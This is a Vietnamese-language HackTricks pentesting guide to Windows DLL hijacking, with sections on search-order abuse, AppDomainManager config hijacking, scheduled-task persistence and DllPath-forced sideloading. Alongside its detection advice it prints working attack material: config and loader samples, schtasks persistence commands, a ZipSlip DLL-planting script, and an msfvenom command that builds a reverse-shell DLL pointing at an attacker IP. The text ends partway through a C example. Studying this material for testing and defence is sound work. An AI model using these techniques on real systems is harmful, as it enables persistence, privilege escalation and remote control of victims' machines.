# <span class="translation-source-anchor" id="dll-hijacking"></span>Chiếm quyền DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

Chiếm quyền DLL là việc thao túng một ứng dụng đáng tin cậy để ứng dụng đó tải một DLL độc hại. Thuật ngữ này bao gồm một số chiến thuật như **giả mạo DLL, chèn DLL và side-loading DLL**. Phương pháp này chủ yếu được sử dụng để thực thi mã, duy trì sự hiện diện và, ít phổ biến hơn, leo thang đặc quyền. Dù ở đây tập trung vào việc leo thang đặc quyền, phương thức chiếm quyền vẫn nhất quán giữa các mục tiêu.

### <span class="translation-source-anchor" id="common-techniques"></span>Các kỹ thuật phổ biến

Có một số phương pháp được sử dụng để chiếm quyền DLL, hiệu quả của mỗi phương pháp tùy thuộc vào chiến lược tải DLL của ứng dụng:<sup>[[4]](#references)</sup>

1. **Thay thế DLL**: Thay DLL thật bằng một DLL độc hại, có thể sử dụng DLL Proxying để giữ lại chức năng của DLL gốc.
2. **Chiếm quyền thứ tự tìm kiếm DLL**: Đặt DLL độc hại trong đường dẫn tìm kiếm đứng trước DLL hợp pháp, khai thác thứ tự tìm kiếm của ứng dụng.
3. **Chiếm quyền DLL ma**: Tạo một DLL độc hại để ứng dụng tải, khiến ứng dụng tưởng rằng đó là một DLL bắt buộc nhưng không tồn tại.
4. **Chuyển hướng DLL**: Sửa đổi các tham số tìm kiếm như `%PATH%` hoặc các tệp `.exe.manifest` / `.exe.local` để chuyển hướng ứng dụng đến DLL độc hại.
5. **Thay thế DLL WinSxS**: Thay DLL hợp pháp bằng một DLL độc hại tương ứng trong thư mục WinSxS, phương pháp thường gắn với side-loading DLL.
6. **Chiếm quyền DLL bằng đường dẫn tương đối**: Đặt DLL độc hại trong một thư mục do người dùng kiểm soát cùng với ứng dụng đã sao chép, tương tự các kỹ thuật Thực thi Proxy nhị phân.

Ứng dụng cũng có thể triển khai **trình tải DLL riêng**. Một tiến trình có đặc quyền có thể liệt kê một thư mục con, chẳng hạn như `Libraries` hoặc `Plugins`, rồi chuyển một DLL được chọn cho một trình trợ giúp, độc lập với thứ tự tìm kiếm DLL thông thường của Windows. Nếu một tài khoản khác có thể tạo tệp trong đúng thư mục đó, hãy xem đây là một đầu mối cần kiểm tra: xác nhận danh tính tiến trình, ACL hiệu lực của thư mục, quy tắc chọn tệp và thao tác tải có thể được kích hoạt. Thư mục có quyền ghi nằm cạnh tệp thực thi không chứng minh rằng tiến trình tải DLL từ đó.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Ghép import PE sau khi cài đặt

Side-loading kiểu cổ điển giữ nguyên PE đáng tin cậy và chiếm quyền phân giải tên DLL. Ngược lại, **ghép import** sửa đổi một PE đã được chương trình đáng tin cậy tải. Kẻ tấn công thêm một import descriptor cùng các mục tra cứu/IAT liên quan cho một DLL do kẻ tấn công kiểm soát. Khi Windows đệ quy phân giải phần phụ thuộc đó, hệ thống ánh xạ DLL vừa thêm và chạy mã khởi tạo của nó bên trong tiến trình vốn hợp pháp. Đây là một sửa đổi PE trên đĩa, không phải cùng thao tác với việc thay một con trỏ hàm IAT đang hoạt động bằng một hook trong thời gian chạy.<sup>[[31]](#references)[[32]](#references)</sup>

PE bị sửa đổi có thể là một DLL trung gian của nhà cung cấp thay vì tệp thực thi do người dùng hoặc Task Scheduler khởi chạy. Một chuỗi có thể tái sử dụng là:<sup>[[32]](#references)</sup>

1. Sao chép tệp thực thi hợp pháp và các phần phụ thuộc của nó vào một thư mục do kẻ tấn công kiểm soát.
2. Vá cấu trúc import của một phần phụ thuộc để chúng tham chiếu đến DLL độc hại, đồng thời giữ lại các export mà phần phụ thuộc cần và hành vi bình thường.
3. Cấu hình một mục tự khởi chạy hoặc tác vụ đã lên lịch để chạy tệp thực thi hợp pháp. Trình tải ánh xạ phần phụ thuộc đã bị sửa đổi, sau đó ánh xạ DLL vừa được import. Xem [Leo thang đặc quyền với Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) để liệt kê tác vụ.
4. Không đặt các tác vụ nặng trong `DllMain`; trình tải được quan sát thấy đã tạo một worker thread và tiếp tục giải mã theo từng giai đoạn tại đó.

Điều này khác với một vụ xâm phạm chuỗi cung ứng từ phía nhà cung cấp khi gói của nhà cung cấp vẫn nguyên vẹn và việc sửa đổi import diễn ra sau khi cài đặt. Hãy phân loại mọi module trong thư mục đã chuẩn bị, không chỉ tệp EXE chủ: so sánh danh sách import và hash của các phần phụ thuộc với bản cài đặt đáng tin cậy, xác minh chữ ký và điều tra các tệp nhị phân của nhà cung cấp được khởi chạy từ những vị trí có quyền ghi bất thường như `C:\ProgramData`. Một tác vụ đã lên lịch trỏ đến trình báo cáo sự cố hoặc trình cập nhật đã sao chép trong thư mục như vậy là một hướng điều tra đặc biệt hữu ích.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Chiếm quyền AppDomainManager (`<exe>.config` + assembly do kẻ tấn công kiểm soát)

Side-loading DLL kiểu cổ điển không phải là cách duy nhất để khiến một tiến trình **.NET Framework** đáng tin cậy tải mã do kẻ tấn công kiểm soát. Nếu tệp thực thi mục tiêu là một ứng dụng **được quản lý**, CLR cũng kiểm tra một **tệp cấu hình ứng dụng** có tên dựa trên tên tệp thực thi (ví dụ: `Setup.exe.config`). Tệp đó có thể định nghĩa một **AppDomainManager** tùy chỉnh. Nếu cấu hình trỏ đến một assembly do kẻ tấn công kiểm soát được đặt cạnh tệp EXE, CLR sẽ tải assembly đó **trước đường dẫn thực thi thông thường của ứng dụng** và chạy bên trong tiến trình đáng tin cậy.<sup>[[24]](#references)</sup>

Theo lược đồ cấu hình .NET Framework của Microsoft, phải có cả `<appDomainManagerAssembly>` và `<appDomainManagerType>` thì trình quản lý tùy chỉnh mới được sử dụng.<sup>[[16]](#references)[[17]](#references)</sup>

Cấu hình tối thiểu:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Trình quản lý tối giản:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Ghi chú thực tiễn:
- Đây là kỹ thuật **chỉ áp dụng cho .NET Framework**. Kỹ thuật này dựa vào việc phân tích cấu hình của CLR, không dựa vào thứ tự tìm kiếm DLL của Win32.
- Tiến trình chủ thực sự phải là một **EXE được quản lý**. Kiểm tra nhanh: `sigcheck -m target.exe`, `corflags target.exe` hoặc tìm **CLR Runtime Header** trong siêu dữ liệu PE.
- Tên tệp cấu hình phải khớp chính xác với tên tệp thực thi (`<binary>.config`) và thường nằm **cạnh EXE**.
- Kỹ thuật này hữu ích với **các tệp nhị phân đã được Microsoft/nhà cung cấp ký** vì EXE đáng tin cậy vẫn được giữ nguyên trong khi assembly được quản lý độc hại thực thi trong cùng tiến trình.
- Nếu đã có quyền ghi vào thư mục trình cài đặt/cập nhật, có thể dùng chiếm quyền AppDomainManager làm **giai đoạn đầu tiên**, sau đó dùng kỹ thuật nạp DLL bên cạnh cổ điển hoặc nạp phản chiếu cho các giai đoạn tiếp theo.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Kiểu AppDomainManager đã ký làm gadget trong tệp cấu hình

Kỹ thuật chiếm quyền cấu hình AppDomainManager thông thường ở trên trỏ đến một assembly của kẻ tấn công. Một hướng khác trên .NET Framework sử dụng một **assembly đã ký**, được đặt cạnh tiến trình chủ hoặc có thể được phân giải theo cách khác, trong đó kiểu manager đọc dữ liệu phụ do kẻ tấn công kiểm soát. Kẻ tấn công vẫn cần kiểm soát tệp `.exe.config` nằm cạnh tiến trình chủ được quản lý và các tệp phụ; chữ ký trên assembly được chọn không khiến đầu vào cấu hình của nó trở nên an toàn. Cơ chế cấu hình này là hành vi AppDomainManager đã được xác lập, còn chuỗi liên kết với kiểu đã ký bên dưới được phát hiện trong quá trình phân tích NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Trong chuỗi đó, cấu hình chọn `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` từ `Microsoft.HostIntegration.Connectors`. Quá trình khởi tạo của kiểu này tìm `fabric.config` trong thư mục ứng dụng. Một mục `customType` đặt tên `System.Resources.ResXResourceSet` và cung cấp `Resources.resx` làm đối số hàm tạo, từ đó gọi đến một trình phân tích tài nguyên mà không cần cung cấp DLL manager do kẻ tấn công tạo ra. Điều này đòi hỏi assembly đã ký liên quan đến AppFabric và các lớp framework được nêu tên phải được phân giải trên máy đích; đây không phải đặc tính phổ quát của mọi EXE được quản lý.<sup>[[35]](#references)</sup> AppDomainManager được cấu hình cũng yêu cầu ứng dụng chạy với toàn quyền tin cậy; nếu không, CLR sẽ ném `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Nội dung `Resources.resx` là điểm tiếp nhận giải tuần tự hóa, không chỉ đơn thuần là một tệp dữ liệu; xem [RESX to BinaryFormatter and XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Trong giai đoạn được báo cáo, bộ tải XAML cũng tạo khóa AES từ giá trị băm SHA-256 của **toàn bộ dòng lệnh của máy chủ đã chuyển thành chữ thường** và dùng 16 byte đầu tiên của blob đã giải mã làm IV. Do đó, phát lại các tệp với một dòng lệnh khác sẽ khiến quá trình giải mã thất bại trước khi XAML tiếp theo được tải.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager làm trình tải xuống + bộ khởi chạy tác vụ đã lên lịch

Một kiểu xâm nhập thực tế là kết hợp EXE .NET đáng tin cậy với cả một `*.config` độc hại lẫn một DLL AppDomainManager độc hại chỉ hoạt động như một **bộ khởi chạy nhỏ**:<sup>[[25]](#references)</sup>

1. Người dùng khởi chạy một trình cài đặt hoặc trình cập nhật .NET đã ký từ một vị trí có vẻ đáng tin, chẳng hạn như `%USERPROFILE%\Downloads`.
2. Tệp config nằm bên cạnh khiến CLR tải assembly của kẻ tấn công **trước khi logic ứng dụng hợp pháp bắt đầu**.
3. Trình quản lý độc hại thực hiện **kiểm tra đường dẫn** (ví dụ: chỉ tiếp tục nếu EXE máy chủ đang chạy từ `Downloads`, và chỉ cho phép giai đoạn thứ hai chạy từ `%LOCALAPPDATA%`).
4. Nếu kiểm tra đạt yêu cầu, nó tải payload thực vào một đường dẫn mà người dùng có thể ghi, chẳng hạn như `%LOCALAPPDATA%\PerfWatson2.exe`, rồi thiết lập cơ chế duy trì bằng tác vụ đã lên lịch.

Vì sao biến thể này đáng chú ý:
- EXE máy chủ đã ký không thay đổi, vì vậy hoạt động phân tích chỉ băm tệp nhị phân chính có thể bỏ sót vụ xâm nhập.
- Cách **chống phân tích dựa trên đường dẫn** đơn giản rất phổ biến: di chuyển bộ ba ZIP/EXE/DLL sang Desktop, Temp hoặc một đường dẫn sandbox có thể cố ý làm đứt chuỗi.
- DLL AppDomainManager ở giai đoạn đầu có thể giữ kích thước nhỏ và ít gây chú ý, trong khi implant thực sự được tải xuống sau đó.

Ví dụ duy trì tối giản thường gặp với kiểu này:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Ghi chú:
- ` /rl highest` nghĩa là **cao nhất hiện có** cho người dùng/phiên đó; bản thân nó không đảm bảo nâng quyền lên SYSTEM.
- Kỹ thuật này thường được phân loại phù hợp hơn là **thực thi/duy trì hiện diện thông qua lạm dụng cấu hình .NET** thay vì chiếm quyền DLL cổ điển bằng cách lợi dụng thứ tự tìm kiếm, dù các operator thường kết hợp cả hai.

Các điểm cần phát hiện:
- Các tệp thực thi .NET đã ký được khởi chạy từ **đường dẫn giải nén ZIP**, `Downloads`, `%TEMP%` hoặc các thư mục khác mà người dùng có quyền ghi, đồng thời có tệp `<exe>.config` **nằm cùng thư mục**.
- Các tác vụ đã lên lịch mới có hành động trỏ đến `%LOCALAPPDATA%`, `%APPDATA%` hoặc `Downloads`, với tên bắt chước trình cập nhật của trình duyệt/nhà cung cấp.
- Các tiến trình bootstrap được quản lý có thời gian tồn tại ngắn, ngay lập tức tải xuống một EXE khác, rồi khởi chạy `schtasks.exe`.
- Các mẫu thoát sớm trừ khi đường dẫn tệp thực thi khớp với thư mục hồ sơ người dùng dự kiến.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Chiếm quyền một tác vụ đã lên lịch hiện có để khởi chạy lại chuỗi sideload

Để duy trì hiện diện, đừng chỉ tìm kiếm **việc tạo tác vụ mới**. Một số nhóm xâm nhập chờ đến khi trình cài đặt hợp pháp tạo **tác vụ cập nhật thông thường**, rồi **ghi đè hành động của tác vụ** để tên, tác giả và trình kích hoạt hiện có vẫn quen thuộc với người phòng thủ.

Quy trình có thể tái sử dụng:
1. Cài đặt/chạy phần mềm hợp pháp và xác định tác vụ mà phần mềm thường tạo.
2. Xuất XML của tác vụ và ghi lại các giá trị `<Exec><Command>` / `<Arguments>` hiện tại.<sup>[[23]](#references)</sup>
3. Chỉ thay thế hành động để tác vụ khởi chạy **EXE máy chủ đáng tin cậy** của bạn từ một thư mục staging mà người dùng có quyền ghi; tệp này sau đó sẽ sideload hoặc nạp payload thực qua AppDomain.
4. Đăng ký lại cùng tên tác vụ thay vì tạo một dấu vết duy trì hiện diện mới dễ thấy.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Vì sao cách này kín đáo hơn:
- Tên tác vụ vẫn có thể trông hợp pháp (ví dụ: trình cập nhật của nhà cung cấp).
- **Dịch vụ Task Scheduler** khởi chạy tác vụ, vì vậy việc xác thực tiến trình cha/tổ tiên thường thấy chuỗi lập lịch như mong đợi thay vì `explorer.exe`.
- Các nhóm DFIR chỉ tìm kiếm **tên tác vụ mới** có thể bỏ sót một tác vụ vốn đã được đăng ký nhưng giờ đây hành động của nó trỏ đến `%LOCALAPPDATA%`, `%APPDATA%` hoặc một đường dẫn khác do kẻ tấn công kiểm soát.

Các điểm truy vấn nhanh để săn tìm:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- So sánh XML trong `C:\Windows\System32\Tasks\*` và metadata trong `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` với bản cơ sở.
- Cảnh báo khi **tác vụ cập nhật trông như của nhà cung cấp** thực thi từ **các thư mục mà người dùng có thể ghi** hoặc khởi chạy một tệp EXE .NET cùng với tệp `*.config` nằm bên cạnh.

> [!TIP]
> Để xem chuỗi từng bước kết hợp việc dàn dựng HTML, cấu hình AES-CTR và implant .NET với kỹ thuật sideloading DLL, hãy xem quy trình bên dưới.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Gắn một stage được sideload vào dòng lệnh dịch vụ

Một DLL được sideload có thể yêu cầu nhiều hơn tên EXE host và tên DLL như mong đợi. Mandiant mô tả một loader gắn việc giải mã payload với một đối số dòng lệnh và tên của tệp thực thi host.<sup>[[33]](#references)</sup> Trong một chuỗi về sau được hỗ trợ bởi dịch vụ, một host hợp pháp được sao chép đã tải `mscoree.dll` nằm bên cạnh, xuất hàm `LockClrVersion` và chỉ giải mã stage nhúng sau khi suy ra khóa AES-128 từ đối số dịch vụ và basename của tệp thực thi host. Mỗi đầu vào được cắt ngắn hoặc đệm NUL đến 16 byte; khóa theo từng byte là `argument XOR embedded_key XOR executable_basename`, sau đó payload được giải mã bằng AES-CBC không đệm. Việc đổi tên host hoặc khởi chạy nó mà không có đối số mong đợi sẽ làm thay đổi khóa và ngăn stage này giải mã, ngay cả khi DLL vẫn được tải. Hãy giữ nguyên chính xác đối số dòng lệnh và basename khi tái tạo hoặc phân tích biến thể này.<sup>[[34]](#references)</sup>

Đây là một **cổng kiểm soát payload được xếp lớp trên kỹ thuật sideloading DLL thông thường**, không phải quy tắc tìm kiếm DLL mới hay một nguyên thủy leo thang đặc quyền tự thân. Ngữ cảnh bảo mật của dịch vụ quyết định cấp đặc quyền đạt được. Quy trình C2 qua [GitHub issue/tệp](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) ghi lại riêng phương thức truyền tải về sau.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Tìm DLL bị thiếu

Cách phổ biến nhất để tìm DLL bị thiếu trong hệ thống là chạy [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) từ sysinternals, **thiết lập** **2 bộ lọc sau**:

![Kỹ thuật phổ biến - Tìm DLL bị thiếu: Cách phổ biến nhất để tìm DLL bị thiếu trong hệ thống là chạy procmon từ sysinternals, thiết lập 2 bộ lọc sau](<../../../images/image (961).png>)

![Kỹ thuật phổ biến - Tìm DLL bị thiếu: Cách phổ biến nhất để tìm DLL bị thiếu trong hệ thống là chạy procmon từ sysinternals, thiết lập 2 bộ lọc sau](<../../../images/image (230).png>)

và chỉ hiển thị **Hoạt động hệ thống tệp**:

![Kỹ thuật phổ biến - Tìm DLL bị thiếu: và chỉ hiển thị Hoạt động hệ thống tệp](<../../../images/image (153).png>)

Nếu bạn đang tìm **các DLL bị thiếu nói chung**, hãy **để** công cụ chạy trong **vài giây**.\
Nếu bạn đang tìm **DLL bị thiếu bên trong một tệp thực thi cụ thể**, hãy đặt thêm bộ lọc như **"Process Name" "contains" `<exec name>`**, thực thi tệp đó rồi dừng thu thập sự kiện.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Khai thác DLL bị thiếu

Để leo thang đặc quyền, hãy tìm một **DLL mà tiến trình có đặc quyền cố tải** từ vị trí bạn có thể ghi vào. Điều này có thể xảy ra khi bạn kiểm soát một thư mục được tìm kiếm trước thư mục chứa DLL hợp pháp, hoặc khi DLL được yêu cầu không tồn tại và bạn có thể ghi vào một trong các thư mục được tìm kiếm.

### <span class="translation-source-anchor" id="dll-search-order"></span>Thứ tự tìm kiếm DLL

**Trong** [**tài liệu của Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **bạn có thể tìm hiểu cụ thể cách các DLL được tải.**

**Các ứng dụng Windows** tìm DLL bằng cách tuân theo một tập hợp **đường dẫn tìm kiếm được xác định trước**, theo một trình tự cụ thể. Vấn đề chiếm quyền DLL phát sinh khi một DLL độc hại được đặt có chủ đích trong một trong những thư mục này, nhằm đảm bảo nó được tải trước DLL chính thống. Một cách ngăn chặn là đảm bảo ứng dụng sử dụng đường dẫn tuyệt đối khi tham chiếu đến các DLL cần thiết.

Bạn có thể xem **thứ tự tìm kiếm DLL trên các hệ thống 32-bit** bên dưới:

1. Thư mục mà ứng dụng được tải từ đó.
2. Thư mục hệ thống. Sử dụng hàm [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) để lấy đường dẫn của thư mục này.(_C:\Windows\System32_)
3. Thư mục hệ thống 16-bit. Không có hàm nào lấy được đường dẫn của thư mục này, nhưng hệ thống vẫn tìm kiếm trong đó. (_C:\Windows\System_)
4. Thư mục Windows. Sử dụng hàm [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) để lấy đường dẫn của thư mục này.
   1. (_C:\Windows_)
5. Thư mục hiện tại.
6. Các thư mục được liệt kê trong biến môi trường PATH. Lưu ý rằng danh sách này không bao gồm đường dẫn theo từng ứng dụng được chỉ định bởi khóa registry **App Paths**. Khóa **App Paths** không được sử dụng khi tính toán đường dẫn tìm kiếm DLL.

Đây là thứ tự tìm kiếm **mặc định** khi **SafeDllSearchMode** được bật. Khi tính năng này bị tắt, thư mục hiện tại được đưa lên vị trí thứ hai. Để tắt tính năng này, hãy tạo giá trị registry **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** và đặt giá trị là 0 (mặc định là bật).

Nếu hàm [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) được gọi với **LOAD_WITH_ALTERED_SEARCH_PATH**, quá trình tìm kiếm bắt đầu từ thư mục của mô-đun thực thi mà **LoadLibraryEx** đang tải.

Cuối cùng, DLL có thể được tải bằng đường dẫn tuyệt đối thay vì theo tên. Trong trường hợp đó, Windows chỉ tìm DLL tại đường dẫn đó; các phần phụ thuộc được yêu cầu theo tên vẫn tuân theo thứ tự tìm kiếm áp dụng.

Còn có những cách khác để thay đổi thứ tự tìm kiếm, nhưng tôi sẽ không giải thích chúng ở đây.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Ghép chuỗi một primitive ghi tệp tùy ý thành chiếm quyền DLL bị thiếu

**Kỹ thuật liên quan:** [chuyển đổi mount-point được kiểm soát bằng oplock nhằm chống lại hoạt động khắc phục có đặc quyền](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Sử dụng các bộ lọc **ProcMon** (`Process Name` = EXE đích, `Path` ends with `.dll`, `Result` = `NAME NOT FOUND`) để thu thập tên DLL mà tiến trình dò tìm nhưng không tìm thấy.<sup>[[14]](#references)</sup>
2. Nếu tệp nhị phân chạy theo **lịch trình/dịch vụ**, việc đặt một DLL có một trong những tên đó vào **thư mục ứng dụng** (mục số 1 trong thứ tự tìm kiếm) sẽ khiến DLL được tải trong lần thực thi tiếp theo. Trong một trường hợp về trình quét .NET, tiến trình tìm `hostfxr.dll` trong `C:\samples\app\` trước khi tải bản thật từ `C:\Program Files\dotnet\fxr\...`.
3. Tạo một DLL payload (ví dụ: reverse shell) với bất kỳ export nào: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Nếu primitive của bạn là **ghi tùy ý kiểu ZipSlip**, hãy tạo một tệp ZIP có mục thoát khỏi thư mục giải nén để DLL được đặt vào thư mục ứng dụng:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Đưa gói lưu trữ vào inbox/share được giám sát; khi tác vụ đã lên lịch khởi chạy lại tiến trình, tiến trình sẽ tải DLL độc hại và thực thi mã của bạn với tư cách tài khoản dịch vụ.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Đặt tệp vào thư mục DLL sideload thông qua cấu hình

Một **cấu hình tài nguyên** được tải từ xa, chứ không chỉ một manifest cập nhật tệp thực thi, có thể quyết định vị trí mà ứng dụng khách lưu các tệp đã tải xuống. Trong các bản phát hành Windows Sogou Input Method trước 16.10 bị ảnh hưởng, `SGTool.exe --appid=scdreg -update` tải cấu hình biểu tượng từ điển mang thương hiệu qua HTTP. Phản hồi được mã hóa bằng AES-256-CBC với khóa và IV được nhúng trong `SGTool.exe`, do đó việc mã hóa không xác thực máy chủ. Kẻ tấn công kiểm soát việc phân giải DNS hoặc phản hồi HTTP có thể cung cấp một cấu hình mã hóa thay thế. Các URL tải xuống, giá trị `md5` tương ứng và trường đích `icon` có thể được thay đổi đồng thời; checksum xác thực các tệp do kẻ tấn công chọn chứ không xác thực nguồn gốc từ nhà cung cấp.<sup>[[36]](#references)</sup>

Theo dõi **trường cấu hình → tệp được lưu → trình kích hoạt thực thi**. Trong trường hợp này, các mục biểu tượng giả mạo đã lưu một tệp thực thi được ký dưới dạng `\SogouInput\Components\SogouComMgr.exe` và một DLL dưới dạng `\SogouInput\Components\libcef.dll`. Một lần cài đặt hoặc tải thành phần sau đó khởi chạy trình quản lý đã bị thay thế, trình quản lý này tải DLL nằm cạnh nó. Ngoài ra, trình quản lý hợp pháp có thể khởi chạy tệp thực thi trợ giúp được triển khai từ thư mục phiên bản `\Components\biz_center\<version_number>\` khi xử lý `-invoke BizCenterComBundle BizCenterCom`; sau đó, trình trợ giúp sideload DLL nằm cạnh nó. Không thể sử dụng đồng thời hai đường này: đường thứ nhất thay thế trình quản lý cần thiết cho đường thứ hai. Cả hai đều có thể làm gián đoạn ứng dụng, và phiên bản thành phần mới có thể bỏ qua thư mục phiên bản đã được triển khai. Việc thực thi diễn ra trong ngữ cảnh của thành phần, không mặc nhiên có đặc quyền nâng cao. Để biết thêm về ranh giới siêu dữ liệu/checksum không xác thực có liên quan, xem [chiếm quyền trình cập nhật tự động](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Ép sideload bằng RTL_USER_PROCESS_PARAMETERS.DllPath

Một cách nâng cao để tác động xác định đến đường dẫn tìm kiếm DLL của một tiến trình mới được tạo là đặt trường DllPath trong RTL_USER_PROCESS_PARAMETERS khi tạo tiến trình bằng các API native của ntdll. Bằng cách cung cấp một thư mục do kẻ tấn công kiểm soát tại đây, có thể buộc tiến trình đích tải DLL độc hại từ thư mục đó nếu tiến trình phân giải DLL được nhập theo tên (không có đường dẫn tuyệt đối và không sử dụng các cờ tải an toàn).

Ý tưởng chính
- Tạo tham số tiến trình bằng RtlCreateProcessParametersEx và cung cấp DllPath tùy chỉnh trỏ đến thư mục do bạn kiểm soát (ví dụ: thư mục chứa dropper/unpacker của bạn).
- Tạo tiến trình bằng RtlCreateUserProcess. Khi tệp nhị phân đích phân giải DLL theo tên, trình tải sẽ tra cứu DllPath được cung cấp này trong quá trình phân giải, cho phép sideload đáng tin cậy ngay cả khi DLL độc hại không nằm cùng thư mục với EXE đích.

Ghi chú/giới hạn
- Điều này ảnh hưởng đến tiến trình con đang được tạo; khác với SetDllDirectory, vốn chỉ ảnh hưởng đến tiến trình hiện tại.
- Tiến trình đích phải nhập hoặc gọi LoadLibrary cho DLL theo tên (không có đường dẫn tuyệt đối và không sử dụng LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Không thể chiếm quyền KnownDLLs và các đường dẫn tuyệt đối được mã hóa cứng. Các export chuyển tiếp và SxS có thể làm thay đổi thứ tự ưu tiên.

Ví dụ C tối giản (ntdll, chuỗi wide, xử lý lỗi được đơn giản hóa):

<details>
<summary>Ví dụ C đầy đủ: ép sideload DLL bằng RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
